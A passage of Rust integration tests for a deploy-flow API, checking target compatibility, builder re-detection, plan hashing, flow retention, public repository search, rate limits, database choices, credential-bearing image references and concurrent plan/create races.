            .call(
                Method::POST,
                "/v1/compute/targets",
                Some(
                    json!({ "kind": "fake", "name": name, "config": { "capabilities": capabilities } }),
                ),
            )
            .await;
        assert_eq!(status, StatusCode::CREATED, "{made}");
        made["id"].as_str().unwrap().to_owned()
    };
    let open = target("dfl-open", true, true).await;
    let closed = target("dfl-closed", false, true).await;
    let plain = target("dfl-plain", true, false).await;
    let listed = async |client: &mut Client, flow: &str| -> Value {
        let (status, body) = client
            .call(
                Method::GET,
                &format!("/v1/deploy-flow/flows/{flow}/targets"),
                None,
            )
            .await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert_eq!(body["flow"], flow);
        body
    };

    // An app with a port: routed, so it needs public ingress.
    let express = load("express-api", Visibility::Public);
    let (status, app_flow) = detect(&mut alice, json!({ "repository": express })).await;
    assert_eq!(status, StatusCode::CREATED, "{app_flow}");
    assert_eq!(app_flow["detection"]["port"], 3000);
    let flow = app_flow["flow"].as_str().unwrap().to_owned();
    let answer = listed(&mut alice, &flow).await;
    assert_eq!(lacks_of(&answer, &closed), ["public_ingress"], "{answer}");
    assert!(lacks_of(&answer, &open).is_empty(), "the control: {answer}");
    let why = answer["targets"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["id"] == closed)
        .unwrap()["lacks"][0]["why"]
        .clone();
    assert!(why.as_str().unwrap().contains("no public address"), "{why}");
    // A target that does not build, beside two that do: they build for themselves only, and no
    // executor here offers this workspace a builder, so the build is a lack. With a builder it is
    // said only: `a_target_that_does_not_build_is_offered_when_a_builder_serves_it`.
    assert_eq!(lacks_of(&answer, &plain), ["build"], "{answer}");

    // The chosen target's lacks, in the detection, are the same answer: its items not `ok` (an
    // item said only, `ok: true`, is no lack).
    let items = |detected: &Value| -> Vec<String> {
        detected["detection"]["compatibility"]["items"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|i| i["ok"] == false)
            .map(|i| i["item"].as_str().unwrap().to_owned())
            .collect()
    };
    let (_, on_closed) = detect(
        &mut alice,
        json!({ "repository": express, "target": closed }),
    )
    .await;
    assert_eq!(items(&on_closed), ["public_ingress"], "{on_closed}");
    // Chosen, the target that does not build lacks the build too: the two listed that build do not
    // build for it.
    let (_, on_plain) = detect(
        &mut alice,
        json!({ "repository": express, "target": plain }),
    )
    .await;
    assert_eq!(items(&on_plain), ["build"], "{on_plain}");

    // A flow of no one here.
    let (status, body) = alice
        .call(
            Method::GET,
            "/v1/deploy-flow/flows/dfl_01zzzzzzzzzzzzzzzzzzzzzzzz/targets",
            None,
        )
        .await;
    assert_eq!(status, StatusCode::NOT_FOUND, "{body}");
}

/// A target that does not build is offered, its build said only, when a builder off the workspace's
/// targets serves the workspace (a builder node: the fake executor's default). It lacks the build
/// when the executors offer the workspace no builder, and when the only one is another target's own
/// build capacity (a target that builds), which builds for that target only. An executor that does
/// not answer leaves it a note, not a lack. The chosen target's lacks, in the detection, are the
/// same answer.
#[cfg(all(feature = "plugin-builds", feature = "plugin-builder-fake"))]
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_target_that_does_not_build_is_offered_when_a_builder_serves_it() {
    use ever_one_build_api::{BuilderInfo, BuilderTier};
    use ever_one_plugin_builder_fake::{default_builder, shared};

    let Some(app) = app_with(
        "http://localhost:8970",
        json!({ "builder-fake": { "enabled": true } }),
    )
    .await
    else {
        return;
    };
    let (mut alice, ws) = owner(&app, "dfl-builders").await;
    let (status, made) = alice
        .call(
            Method::POST,
            "/v1/compute/targets",
            Some(json!({ "kind": "fake", "name": "dfl-plain-box",
                         "config": { "capabilities": { "public_ingress": true } } })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{made}");
    let plain = made["id"].as_str().unwrap().to_owned();
    // Another target, which builds: its own build capacity is a builder of the `target` tier under
    // its id, as the executors make one.
    let (status, made) = alice
        .call(
            Method::POST,
            "/v1/compute/targets",
            Some(json!({ "kind": "fake", "name": "dfl-building-box",
                         "config": { "capabilities": { "public_ingress": true,
                                                       "build": { "engine": "fake" } } } })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{made}");
    let building = made["id"].as_str().unwrap().to_owned();
    let express = load("express-api", Visibility::Public);
    let (status, detected) = detect(&mut alice, json!({ "repository": express })).await;
    assert_eq!(status, StatusCode::CREATED, "{detected}");
    let flow = detected["flow"].as_str().unwrap().to_owned();
    let listed = async |client: &mut Client| -> Value {
        let (status, body) = client
            .call(
                Method::GET,
                &format!("/v1/deploy-flow/flows/{flow}/targets"),
                None,
            )
            .await;
        assert_eq!(status, StatusCode::OK, "{body}");
        body
    };
    let target_builder = BuilderInfo {
        id: building.clone(),
        tier: BuilderTier::Target,
        ..default_builder()
    };

    shared().set_builders(ws, vec![]);
    let no_builder = listed(&mut alice).await;
    assert_eq!(
        lacks_of(&no_builder, &plain),
        ["build"],
        "no builder: {no_builder}"
    );
    shared().set_builders(ws, vec![target_builder]);
    let targets_own = listed(&mut alice).await;
    assert_eq!(
        lacks_of(&targets_own, &plain),
        ["build"],
        "another target's own: {targets_own}"
    );
    shared().set_builders(ws, vec![default_builder()]);
    let builder_node = listed(&mut alice).await;
    assert!(
        lacks_of(&builder_node, &plain).is_empty(),
        "a builder node: {builder_node}"
    );
    let entry = builder_node["targets"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["id"] == plain.as_str())
        .unwrap()
        .clone();
    assert_eq!(
        (&entry["notes"][0]["item"], &entry["notes"][0]["ok"]),
        (&json!("build"), &json!(true)),
        "{entry}"
    );

    // The detection's compatibility for the target chosen: the same answer.
    let build_item = |detected: &Value| -> Value {
        detected["detection"]["compatibility"]["items"]
            .as_array()
            .unwrap()
            .iter()
            .find(|i| i["item"] == "build")
            .cloned()
            .unwrap_or_else(|| panic!("a build item: {detected}"))
    };
    let (_, served) = detect(
        &mut alice,
        json!({ "repository": express, "target": plain }),
    )
    .await;
    assert_eq!(build_item(&served)["ok"], true, "{served}");
    shared().set_builders(ws, vec![]);
    let (_, unserved) = detect(
        &mut alice,
        json!({ "repository": express, "target": plain }),
    )
    .await;
    assert_eq!(build_item(&unserved)["ok"], false, "{unserved}");

    // An executor that does not answer: whether a builder serves the target is not known, so the
    // build is a note, never a lack, and a passing error does not disable the target. Listed and
    // chosen alike. Each time, the log says which executor did not answer and why; only this test
    // silences an executor.
    let captured = super::logs::install();
    let silent = "deploy-flow: an executor did not list its builders";
    super::logs::watch(silent);
    shared().set_builders(ws, vec![default_builder()]);
    shared().set_answers(ws, false);
    let unanswered = listed(&mut alice).await;
    let (_, unknown) = detect(
        &mut alice,
        json!({ "repository": express, "target": plain }),
    )
    .await;
    shared().set_answers(ws, true);
    assert!(captured, "the log capture is the process's subscriber");
    assert!(
        super::logs::seen(silent) >= 2,
        "the targets list and the detection each log the silent executor: {}",
        super::logs::seen(silent)
    );
    assert!(
        lacks_of(&unanswered, &plain).is_empty(),
        "an executor that does not answer: {unanswered}"
    );
    let entry = unanswered["targets"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["id"] == plain.as_str())
        .unwrap()
        .clone();
    assert_eq!(
        (&entry["notes"][0]["item"], &entry["notes"][0]["ok"]),
        (&json!("build"), &json!(true)),
        "{entry}"
    );
    assert!(
        entry["notes"][0]["why"]
            .as_str()
            .is_some_and(|w| w.contains("did not answer")),
        "{entry}"
    );
    assert_eq!(build_item(&unknown)["ok"], true, "{unknown}");
}

/// A builder asked for is a detect field. A static framework's site beside a Dockerfile, switched
/// to a static site, is detected again: its port moves from the Dockerfile's to the static server's
/// 8080, the route with it, and the app's build strategy is the one asked, with the folder it
/// serves. With no builder the plan writes no build block. A builder that gives no build is a
/// blocker: the detector's Dockerfile for a site with no start command, a Node server as a static
/// site, a Dockerfile the directory does not have. An image is never built.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_builder_asked_detects_again_and_the_port_and_the_route_follow() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-builder").await;
    let repo = format!(
        "site-{}",
        ulid::Ulid::new().to_string().to_lowercase()[18..].to_owned()
    );
    let files = std::collections::BTreeMap::from([
        (
            "Dockerfile".to_owned(),
            "FROM node:22\nCOPY . .\nEXPOSE 3000\nCMD [\"npx\", \"vite\", \"preview\"]\n".to_owned(),
        ),
        (
            "package.json".to_owned(),
            r#"{ "name": "site", "scripts": { "build": "vite build" }, "devDependencies": { "vite": "5.0.0" } }"#
                .to_owned(),
        ),
        ("index.html".to_owned(), "<div id=\"app\"></div>\n".to_owned()),
    ]);
    ever_one_plugin_vcs_fake::scripted::FakeHost::new()
        .fake()
        .put_repo("fake-org", &repo, &files, Visibility::Public)
        .unwrap();
    let address = format!("fake:fake-org/{repo}");
    let (status, detected) = detect(&mut alice, json!({ "repository": address })).await;
    assert_eq!(status, StatusCode::CREATED, "{detected}");
    assert_eq!(
        detected["detection"]["builders"],
        json!(["dockerfile", "static"])
    );
    assert_eq!(detected["detection"]["port"], 3000);
    let flow = detected["flow"].as_str().unwrap().to_owned();
    let spec_of = |planned: &Value| -> Value {
        planned["operations"]
            .as_array()
            .unwrap()
            .iter()
            .find(|o| o["op"] == "create_resource")
            .unwrap()["input"]["spec"]
            .clone()
    };
    let before = plan(&mut alice, json!({ "flow": flow })).await;
    let spec = spec_of(&before);
    assert!(spec.get("build").is_none(), "{spec}");
    assert_eq!(spec["processes"][0]["ports"][0]["port"], 3000);

    let site = plan(&mut alice, json!({ "flow": flow, "builder": "static" })).await;
    let spec = spec_of(&site);
    assert_eq!(
        spec["build"],
        json!({ "strategy": "static", "output_dir": "dist" }),
        "{spec}"
    );
    assert_eq!(spec["processes"][0]["ports"][0]["port"], 8080, "{spec}");
    assert_eq!(
        spec["routes"],
        json!([{ "name": "web", "process": "web", "port": "http" }])
    );
    assert!(spec["processes"][0].get("command").is_none(), "{spec}");
    assert_ne!(site["plan_hash"], before["plan_hash"]);
    // The flow holds the detection read again, and the builder it was asked with.
    let (status, view) = alice
        .call(Method::GET, &format!("/v1/deploy-flow/flows/{flow}"), None)
        .await;
    assert_eq!(status, StatusCode::OK, "{view}");
    assert_eq!(view["detection"]["kind"], "static");
    assert_eq!(view["detection"]["builder"], "static");
    assert_eq!(view["detection"]["detected_builder"], "dockerfile");
    assert_eq!(view["detection"]["port"], 8080);
    assert_eq!(view["input"]["detect"]["builder"], "static");

    // Another ref is read afresh: the builder asked for the old one goes with it, and the rules'
    // builder is back.
    let moved = plan(&mut alice, json!({ "flow": flow, "ref": "main" })).await;
    assert!(spec_of(&moved).get("build").is_none(), "{moved}");
    assert_eq!(spec_of(&moved)["processes"][0]["ports"][0]["port"], 3000);
    let (_, view) = alice
        .call(Method::GET, &format!("/v1/deploy-flow/flows/{flow}"), None)
        .await;
    assert_eq!(view["detection"]["builder"], "dockerfile", "{view}");
    assert!(view["input"]["detect"].get("builder").is_none(), "{view}");

    // A builder that gives no build: a blocker, and the plan is blocked.
    let refused = |planned: &Value| {
        assert_eq!(planned["blocked"], true, "{planned}");
        assert!(
            planned["findings"]
                .as_array()
                .unwrap()
                .iter()
                .any(|f| f["code"] == "detect.builder_unavailable" && f["level"] == "blocker"),
            "{planned}"
        );
    };
    // The site has no start command for the detector's Dockerfile.
    refused(&plan(&mut alice, json!({ "flow": flow, "builder": "detect" })).await);
    // A Node server has no files to serve, and no Dockerfile to build from.
    let express = load("express-api", Visibility::Public);
    let (_, server) = detect(&mut alice, json!({ "repository": express })).await;
    assert_eq!(
        server["detection"]["builders"],
        json!(["detect"]),
        "{server}"
    );
    let server = server["flow"].as_str().unwrap().to_owned();
    refused(&plan(&mut alice, json!({ "flow": server, "builder": "static" })).await);
    refused(
        &plan(
            &mut alice,
            json!({ "flow": server, "builder": "dockerfile" }),
        )
        .await,
    );

    // An image is run as it is: no builder to ask for.
    let (status, body) = detect(
        &mut alice,
        json!({ "repository": "registry.example.com/acme/shop:1", "builder": "static" }),
    )
    .await;
    assert_eq!(status, StatusCode::BAD_REQUEST, "{body}");
}

/// The Git hosts that search public repositories, for the deploy screen's host select
/// (`deploy-flow.search_hosts`): the fake host searches, and says so; each host listed answers a
/// search, never `host_unsupported`.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_hosts_that_search_are_listed_and_each_one_searches() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-hosts").await;
    let (status, listed) = alice
        .call(Method::GET, "/v1/deploy-flow/search/hosts", None)
        .await;
    assert_eq!(status, StatusCode::OK, "{listed}");
    let hosts: Vec<String> = listed["hosts"]
        .as_array()
        .unwrap()
        .iter()
        .map(|h| h["id"].as_str().unwrap().to_owned())
        .collect();
    assert!(hosts.contains(&"fake".to_owned()), "{listed}");
    for host in &hosts {
        let (status, body) = alice
            .call(
                Method::GET,
                &format!("/v1/deploy-flow/search?query=shop&host={host}"),
                None,
            )
            .await;
        assert_eq!(status, StatusCode::OK, "{host}: {body}");
    }
}

/// The plan's operations come in apply order with their exact inputs; its hash is the same for the
/// same input and changes with any operation input.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_plan_hash_is_stable_and_follows_every_input() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-hash").await;
    let express = load("express-api", Visibility::Public);
    let first = plan(&mut alice, json!({ "repository": express })).await;
    let ops: Vec<&str> = first["operations"]
        .as_array()
        .unwrap()
        .iter()
        .map(|o| o["op"].as_str().unwrap())
        .collect();
    assert_eq!(
        ops,
        [
            "ensure_connection",
            "create_project",
            "create_database",
            "create_resource",
            "deploy"
        ],
        "{first}"
    );
    // The fake builder is installed here: the first deploy goes through the pipeline.
    assert_eq!(first["operations"][4]["input"]["source"]["kind"], "head");
    assert_eq!(
        first["operations"][3]["input"]["spec"]["source"]["repo"],
        express.trim_start_matches("fake:")
    );
    // The default branch is a branch.
    assert_eq!(
        first["operations"][3]["input"]["spec"]["source"]["ref"],
        json!({ "branch": "main" }),
        "{first}"
    );
    assert_eq!(first["source"]["ref"], "main");
    let skipped: Vec<&str> = first["skipped"]
        .as_array()
        .unwrap()
        .iter()
        .map(|s| s["reason"].as_str().unwrap())
        .collect();
    assert!(skipped.contains(&"edge_unavailable"), "{first}");
    let flow = first["flow"].as_str().unwrap();
    let again = plan(&mut alice, json!({ "flow": flow })).await;
    assert_eq!(
        again["plan_hash"], first["plan_hash"],
        "the same input, the same hash"
    );
    let other = plan(&mut alice, json!({ "flow": flow, "name": "api-two" })).await;
    assert_ne!(
        other["plan_hash"], first["plan_hash"],
        "the control: another name"
    );
    let (_, kept) = alice
        .call(Method::GET, &format!("/v1/deploy-flow/flows/{flow}"), None)
        .await;
    assert_eq!(kept["status"], "planned");
    assert_eq!(kept["plan_hash"], other["plan_hash"]);
    // Build commands the plan cannot apply are said and hashed.
    let built = plan(
        &mut alice,
        json!({ "flow": flow, "build": { "install": "npm ci" } }),
    )
    .await;
    assert!(
        built["skipped"]
            .as_array()
            .unwrap()
            .iter()
            .any(|s| s["reason"] == "build_block_unavailable" && s["subject"] == "install: npm ci"),
        "{built}"
    );
    assert_ne!(built["plan_hash"], first["plan_hash"]);
    // The chosen target places what the plan creates, and another target is another plan (the same
    // target twice: the same hash, the control).
    let mut targets = Vec::new();
    for name in ["dfl-hash-a", "dfl-hash-b"] {
        let (status, target) = alice
            .call(
                Method::POST,
                "/v1/compute/targets",
                Some(json!({ "kind": "fake", "name": name })),
            )
            .await;
        assert_eq!(status, StatusCode::CREATED, "{target}");
        targets.push(target["id"].as_str().unwrap().to_owned());
    }
    let on_a = plan(&mut alice, json!({ "flow": flow, "target": targets[0] })).await;
    for op in on_a["operations"].as_array().unwrap() {
        if op["op"] == "create_resource" || op["op"] == "create_database" {
            assert_eq!(
                op["input"]["placement"]["target"],
                targets[0].as_str(),
                "{op}"
            );
        }
    }
    let on_b = plan(&mut alice, json!({ "flow": flow, "target": targets[1] })).await;
    let on_a_again = plan(&mut alice, json!({ "flow": flow, "target": targets[0] })).await;
    assert_ne!(on_a["plan_hash"], on_b["plan_hash"], "another target");
    assert_eq!(
        on_a["plan_hash"], on_a_again["plan_hash"],
        "the same target"
    );
    // A detect field given with the flow answers `pick_port` (it overrides the stored input and
    // detects again); a field naming the repository is refused.
    let ported = plan(&mut alice, json!({ "flow": flow, "port": 4321 })).await;
    let resource = ported["operations"]
        .as_array()
        .unwrap()
        .iter()
        .find(|o| o["op"] == "create_resource")
        .unwrap();
    assert_eq!(
        resource["input"]["spec"]["processes"][0]["ports"][0]["port"], 4321,
        "{ported}"
    );
    let (_, kept) = alice
        .call(Method::GET, &format!("/v1/deploy-flow/flows/{flow}"), None)
        .await;
    assert_eq!(kept["input"]["detect"]["port"], 4321);
    assert_eq!(kept["detection"]["port"], 4321);
    let unported =
        first["operations"][3]["input"]["spec"]["processes"][0]["ports"][0]["port"].clone();
    assert_ne!(
        unported,
        json!(4321),
        "the control: the detected port before"
    );
    let (status, refused) = alice
        .call(
            Method::POST,
            "/v1/deploy-flow/plans",
            Some(json!({ "flow": flow, "host": "fake" })),
        )
        .await;
    assert_eq!(status, StatusCode::BAD_REQUEST, "{refused}");
}

/// Flows are listed page by page and read by id within their workspace only; the daily prune
/// removes a `detected` flow after 7 days (a 6-day-old one stays, the control).
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn flows_are_listed_got_within_their_workspace_and_pruned() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-list").await;
    let (mut bob, _) = owner(&app, "dfl-list-bob").await;
    let express = load("express-api", Visibility::Public);
    let mut ids = Vec::new();
    for _ in 0..3 {
        let (_, out) = detect(&mut alice, json!({ "repository": express })).await;
        ids.push(out["flow"].as_str().unwrap().to_owned());
    }
    let (status, page) = alice
        .call(Method::GET, "/v1/deploy-flow/flows?limit=2", None)
        .await;
    assert_eq!(status, StatusCode::OK, "{page}");
    assert_eq!(page["flows"].as_array().unwrap().len(), 2);
    let next = page["next"].as_str().unwrap().to_owned();
    let (_, rest) = alice
        .call(
            Method::GET,
            &format!("/v1/deploy-flow/flows?limit=2&cursor={next}"),
            None,
        )
        .await;
    assert_eq!(rest["flows"].as_array().unwrap().len(), 1);
    assert_eq!(rest["next"], Value::Null);
    // A planned flow is still listed with its repository (a detected one, the control, always was).
    plan(&mut alice, json!({ "flow": ids[2] })).await;
    let (_, all) = alice
        .call(Method::GET, "/v1/deploy-flow/flows?limit=10", None)
        .await;
    for listed in all["flows"].as_array().unwrap() {
        assert_eq!(listed["repository"], express.as_str(), "{listed}");
    }
    assert!(
        all["flows"]
            .as_array()
            .unwrap()
            .iter()
            .any(|f| f["status"] == "planned")
    );
    let (status, _) = bob
        .call(
            Method::GET,
            &format!("/v1/deploy-flow/flows/{}", ids[0]),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::NOT_FOUND, "another workspace's flow");
    let (status, _) = alice
        .call(
            Method::GET,
            &format!("/v1/deploy-flow/flows/{}", ids[0]),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK, "the control: its own");
    // Retention.
    for (id, days) in [(&ids[0], 8), (&ids[1], 6)] {
        sqlx::query(
            "UPDATE p_deploy_flow.flows SET created_at = now() - make_interval(days => $2)
              WHERE id = $1",
        )
        .bind(id)
        .bind(days)
        .execute(pool)
        .await
        .unwrap();
    }
    let outcome = app
        .jobs
        .handler("deploy-flow.prune")
        .unwrap()
        .run(json!({}))
        .await;
    assert!(matches!(outcome, ever_one_plugin_api::JobOutcome::Done));
    let left: Vec<String> = sqlx::query_scalar(
        "SELECT id FROM p_deploy_flow.flows WHERE workspace_id = $1 ORDER BY id",
    )
    .bind(ws.to_string())
    .fetch_all(pool)
    .await
    .unwrap();
    assert!(!left.contains(&ids[0]), "8 days old: pruned");
    assert!(
        left.contains(&ids[1]) && left.contains(&ids[2]),
        "6 days and new: kept"
    );
}

/// The public search lists public repositories only; detection is limited per workspace a minute
/// (the first ones within the limit are the control).
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn search_lists_public_repositories_and_detection_is_rate_limited() {
    let Some(app) = app_with(
        "http://localhost:8970",
        json!({ "deploy-flow": { "detect_per_minute": 2 } }),
    )
    .await
    else {
        return;
    };
    let (mut alice, _) = owner(&app, "dfl-search").await;
    let stem = format!(
        "srch-{}",
        ulid::Ulid::new().to_string().to_lowercase()[18..].to_owned()
    );
    let files =
        std::collections::BTreeMap::from([("index.html".to_owned(), "<h1>x</h1>".to_owned())]);
    let fake = ever_one_plugin_vcs_fake::scripted::FakeHost::new();
    fake.fake()
        .put_repo("fake-org", &format!("{stem}-a"), &files, Visibility::Public)
        .unwrap();
    fake.fake()
        .put_repo(
            "fake-org",
            &format!("{stem}-b"),
            &files,
            Visibility::Private,
        )
        .unwrap();
    let (status, found) = alice
        .call(
            Method::GET,
            &format!("/v1/deploy-flow/search?query={stem}&host=fake"),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{found}");
    let listed: Vec<&str> = found["repositories"]
        .as_array()
        .unwrap()
        .iter()
        .map(|r| r["name"].as_str().unwrap())
        .collect();
    assert_eq!(listed, [format!("{stem}-a")]);
    let address = format!("fake:fake-org/{stem}-a");
    for _ in 0..2 {
        let (status, out) = detect(&mut alice, json!({ "repository": address })).await;
        assert_eq!(status, StatusCode::CREATED, "{out}");
    }
    let (status, refused) = detect(&mut alice, json!({ "repository": address })).await;
    assert_eq!(status, StatusCode::TOO_MANY_REQUESTS, "{refused}");
    assert_eq!(refused["reason"], "detect_rate_limited");
    // The window is each person's, so one member's detections do not use up the team's.
    let mut dave = super::join(&app, &mut alice, &unique("dfl-search-dave"), "member").await;
    let (status, out) = detect(&mut dave, json!({ "repository": address })).await;
    assert_eq!(
        status,
        StatusCode::CREATED,
        "another member's window: {out}"
    );
    // A plan of a flow reads the repository's facts again and counts in the same window (one
    // detection and one plan pass, the control).
    let (mut carol, _) = owner(&app, "dfl-search-plans").await;
    let (status, out) = detect(&mut carol, json!({ "repository": address })).await;
    assert_eq!(status, StatusCode::CREATED, "{out}");
    let flow = out["flow"].as_str().unwrap().to_owned();
    let (status, first) = carol
        .call(
            Method::POST,
            "/v1/deploy-flow/plans",
            Some(json!({ "flow": flow })),
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{first}");
    let (status, refused) = carol
        .call(
            Method::POST,
            "/v1/deploy-flow/plans",
            Some(json!({ "flow": flow })),
        )
        .await;
    assert_eq!(status, StatusCode::TOO_MANY_REQUESTS, "{refused}");
    assert_eq!(refused["reason"], "detect_rate_limited");
}

/// A new app project with one resource `main-db` of `kind`; the resource's id.
async fn resource_in(client: &mut Client, project: &str, kind: &str) -> String {
    let (status, p) = client
        .call(
            Method::POST,
            "/v1/projects",
            Some(json!({ "name": project, "kind": "app" })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{p}");
    let spec = if kind == "database" {
        json!({ "engine": "postgres" })
    } else {
        json!({ "image": "ghcr.io/acme/web:1" })
    };
    let (status, r) = client
        .call(
            Method::POST,
            "/v1/resources",
            Some(json!({ "project": p["slug"], "environment": "production",
                         "kind": kind, "name": "main-db", "spec": spec })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{r}");
    r["id"].as_str().unwrap().to_owned()
}

/// `database` is `create`, `none` or one of the workspace's own databases (referenced by its name);
/// an image reference with credentials is refused like a repository address with them.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_database_choice_and_image_references_are_checked() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-db-choice").await;
    let (mut bob, _) = owner(&app, "dfl-db-choice-bob").await;
    let express = load("express-api", Visibility::Public);
    let own = resource_in(&mut alice, "dfl-db-own", "database").await;
    let not_a_database = resource_in(&mut alice, "dfl-db-app", "app").await;
    let foreign = resource_in(&mut bob, "dfl-db-foreign", "database").await;
    let planned = plan(
        &mut alice,
        json!({ "repository": express, "database": own,
                "variables": { "DATABASE_URL": "reference" } }),
    )
    .await;
    let ops = planned["operations"].as_array().unwrap();
    assert!(
        ops.iter().all(|o| o["op"] != "create_database"),
        "{planned}"
    );
    let reference = ops
        .iter()
        .find(|o| o["op"] == "set_variable" && o["subject"] == "DATABASE_URL")
        .unwrap();
    assert_eq!(reference["input"]["value"], "${{ main-db.url }}");
    for bad in [
        json!("postgres"),
        json!("res_01ZZZZZZZZZZZZZZZZZZZZZZZZ"),
        json!(foreign),
        json!(not_a_database),
    ] {
        let (status, refused) = alice
            .call(
                Method::POST,
                "/v1/deploy-flow/plans",
                Some(json!({ "repository": express, "database": bad })),
            )
            .await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{bad}: {refused}");
    }
    let (status, refused) = detect(
        &mut alice,
        json!({ "repository": "user:tok@registry.example.com/acme/app:1" }),
    )
    .await;
    assert_eq!(status, StatusCode::BAD_REQUEST, "{refused}");
    assert!(!refused.to_string().contains("tok@"), "{refused}");
    let (status, image) = detect(
        &mut alice,
        json!({ "repository": "registry.example.com/acme/app:1" }),
    )
    .await;
    assert_eq!(status, StatusCode::CREATED, "the control: {image}");
}

/// An operation the plan reuses (the workspace's public connection) does not block a member. Before
/// the connection exists, the platform's public connection needs only `sources:write`, so a member
/// is not blocked by `sources:manage` either way; the plan says whether it reuses one. A reused
/// connection asks `sources:read` and its own action's `sources:write` (made again when it is
/// gone): a member holds both.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_member_is_not_blocked_by_the_connection_made_or_reused() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-reuse").await;
    let mut bob = super::join(&app, &mut alice, &unique("dfl-reuse-bob"), "member").await;
    let express = load("express-api", Visibility::Public);
    let before = plan(&mut bob, json!({ "repository": express })).await;
    assert_eq!(before["operations"][0]["op"], "ensure_connection");
    assert_eq!(before["operations"][0]["reuse"], false);
    assert!(
        !codes(&before["findings"]).contains(&"permission.missing".to_owned()),
        "{before}"
    );
    let (status, con) = alice
        .call(
            Method::POST,
            "/v1/sources/connections",
            Some(json!({ "host": "fake", "kind": "none" })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{con}");
    let after = plan(&mut bob, json!({ "repository": express })).await;
    assert_eq!(after["operations"][0]["reuse"], true, "{after}");
    assert!(
        !codes(&after["findings"]).contains(&"permission.missing".to_owned()),
        "{after}"
    );
}

/// Waits until a query on the flows waits for a row lock.
async fn until_a_plan_waits(pool: &sqlx::PgPool) {
    for _ in 0..super::looks(50) {
        let waiting: i64 = sqlx::query_scalar(
            "SELECT count(*) FROM pg_stat_activity
              WHERE wait_event_type = 'Lock' AND query LIKE '%p_deploy_flow.flows%FOR UPDATE%'",
        )
        .fetch_one(pool)
        .await
        .unwrap();
        if waiting > 0 {
            return;
        }
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    }
    panic!("no plan came to wait on the flow's row");
}

/// A plan whose flow a create took meanwhile writes nothing and says so; the same race without a
/// create (the control) records the plan.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_plan_never_overwrites_a_flow_that_a_create_took() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, _) = owner(&app, "dfl-race").await;
    let express = load("express-api", Visibility::Public);
    let (status, issued) = alice
        .call(
            Method::POST,
            "/v1/account/api-keys",
            Some(json!({ "name": "planner", "scopes": ["deploy-flow:read"] })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{issued}");
    let mut robot = app.client();
    robot.bearer = Some(issued["key"].as_str().unwrap().to_owned());
    for taken in [true, false] {
        let (_, out) = detect(&mut alice, json!({ "repository": express })).await;
        let flow = out["flow"].as_str().unwrap().to_owned();
        let mut lock = pool.begin().await.unwrap();
        sqlx::query("SELECT id FROM p_deploy_flow.flows WHERE id = $1 FOR UPDATE")
            .bind(&flow)
            .execute(&mut *lock)
            .await
            .unwrap();
        let body = json!({ "flow": flow });
        let task = tokio::spawn(async move {
            let answer = robot
                .call(Method::POST, "/v1/deploy-flow/plans", Some(body))
                .await;
            (robot, answer)
        });
        until_a_plan_waits(pool).await;
        if taken {
            sqlx::query("UPDATE p_deploy_flow.flows SET status = 'applying' WHERE id = $1")
                .bind(&flow)
                .execute(&mut *lock)
                .await
                .unwrap();
        }
        lock.commit().await.unwrap();
        let (back, (status, answer)) = task.await.unwrap();
        robot = back;
        let now: String =
            sqlx::query_scalar("SELECT status FROM p_deploy_flow.flows WHERE id = $1")
                .bind(&flow)
                .fetch_one(pool)
                .await
                .unwrap();
        if taken {
            assert_eq!(status, StatusCode::CONFLICT, "{answer}");
            assert_eq!(answer["reason"], "flow_state");
            assert_eq!(now, "applying", "the plan wrote nothing");
        } else {
            assert_eq!(status, StatusCode::OK, "the control: {answer}");
            assert_eq!(now, "planned");
        }
    }
}

// ── Create ──────────────────────────────────────────────────────────────────

/// A POST that must succeed; its answer.
async fn post(client: &mut Client, path: &str, body: Value) -> Value {
    let (status, out) = client.call(Method::POST, path, Some(body)).await;
    assert!(status.is_success(), "{path}: {status} {out}");
    out
}

/// Spec 083: one request key in a workspace answers the first object of `projects.create`,
/// `resources.environments.create`, `resources.create` and `sources.connect`; another key makes
/// another (the control: `shop` then `shop-2`).
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn one_request_key_makes_one_object() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-keys").await;
    let first = post(
        &mut alice,
        "/v1/projects",
        json!({ "name": "shop", "kind": "app", "request_key": "k-1" }),
    )
    .await;
    let again = post(
        &mut alice,
        "/v1/projects",
        json!({ "name": "shop", "kind": "app", "request_key": "k-1" }),
    )
    .await;
    let other = post(
        &mut alice,
        "/v1/projects",
        json!({ "name": "shop", "kind": "app", "request_key": "k-2" }),
    )
    .await;
